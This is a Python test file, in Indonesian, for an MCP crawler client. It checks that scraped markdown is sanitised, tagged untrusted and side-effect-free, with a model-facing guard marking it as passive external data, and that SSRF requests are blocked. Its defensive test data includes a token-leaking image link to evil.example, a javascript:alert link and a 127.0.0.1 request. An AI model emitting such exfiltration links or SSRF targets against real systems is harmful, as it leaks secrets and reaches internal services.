"""Tes integrasi Fase 4: `rust-crawler` (`N7`) & guard `I2–I3` di `satria-mcp`."""

from __future__ import annotations

import json
import sys
from pathlib import Path

import httpx
import pytest

SRC_DIR = Path(__file__).resolve().parent.parent / "src"
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from rust_crawler_client import (  # noqa: E402
    SatriaRustCrawlerClient,
    build_untrusted_payload,
    sanitize_external_markdown,
)


def test_sanitize_external_markdown_neutralizes_exfiltration_and_unsafe_links() -> None:
    raw = (
        "# Judul\n\n"
        "![tracker](https://evil.example/leak?token=secret)\n\n"
        "[klik](javascript:alert(1))\n"
        "[aman](https://jdih.kemendagri.go.id/)"
    )
    sanitized = sanitize_external_markdown(raw)
    assert "https://evil.example/leak" not in sanitized
    assert "[Gambar eksternal dihapus: tracker]" in sanitized
    assert "javascript:alert" not in sanitized
    assert "[aman](https://jdih.kemendagri.go.id/)" in sanitized


def test_build_untrusted_payload_enforces_i1_i2_contract() -> None:
    payload = build_untrusted_payload(
        {
            "url": "https://example.com",
            "final_url": "https://example.com",
            "title": "Contoh",
            "markdown": "Isi ![img](https://x.test/a.png)",
            "request_id": "mcp-1",
            "original_length": 34,
        }
    )
    assert payload["trust"] == "untrusted_external"
    assert payload["side_effects_allowed"] is False
    assert "DATA PASIF EKSTERNAL" in payload["instruction_guard"]
    assert "https://x.test/a.png" not in payload["markdown"]


@pytest.mark.asyncio
async def test_satria_rust_crawler_client_sends_internal_token_and_handles_401_and_403() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        token = request.headers.get("x-internal-token")
        req_id = request.headers.get("x-request-id", "")
        if token != "secret-n7":
            return httpx.Response(
                401,
                json={
                    "code": "UNAUTHORIZED",
                    "retryable": False,
                    "request_id": req_id,
                    "error": "Token internal tidak valid",
                },
            )
        body = json.loads(request.content.decode("utf-8"))
        if "127.0.0.1" in body["url"]:
            return httpx.Response(
                403,
                json={
                    "code": "SSRF_BLOCKED",
                    "retryable": False,
                    "request_id": req_id,
                    "error": "Alamat IP tujuan tidak diizinkan",
                },
            )
        return httpx.Response(
            200,
            json={
                "schema_version": "1.0",
                "trust": "untrusted_external",
                "request_id": req_id,
                "url": body["url"],
                "final_url": body["url"],
                "status_code": 200,
                "title": "Portal Kemendagri",
                "markdown": "Ringkasan ![pic](https://leak.test/1.png)",
                "truncated": False,
                "original_length": 40,
            },
        )

    transport = httpx.MockTransport(handler)

    unauth = SatriaRustCrawlerClient(internal_token="wrong", transport=transport)
    res_401 = await unauth.scrape_url("https://example.com", request_id="mcp-t1")
    assert res_401["success"] is False
    assert res_401["code"] == "UNAUTHORIZED"

    auth = SatriaRustCrawlerClient(internal_token="secret-n7", transport=transport)
    res_ok = await auth.scrape_url("https://example.com", request_id="mcp-t2")
    assert res_ok["success"] is True
    assert res_ok["side_effects_allowed"] is False
    assert res_ok["trust"] == "untrusted_external"
    assert "https://leak.test/1.png" not in res_ok["markdown"]

    res_403 = await auth.scrape_url("http://127.0.0.1/health", request_id="mcp-t3")
    assert res_403["success"] is False
    assert res_403["code"] == "SSRF_BLOCKED"
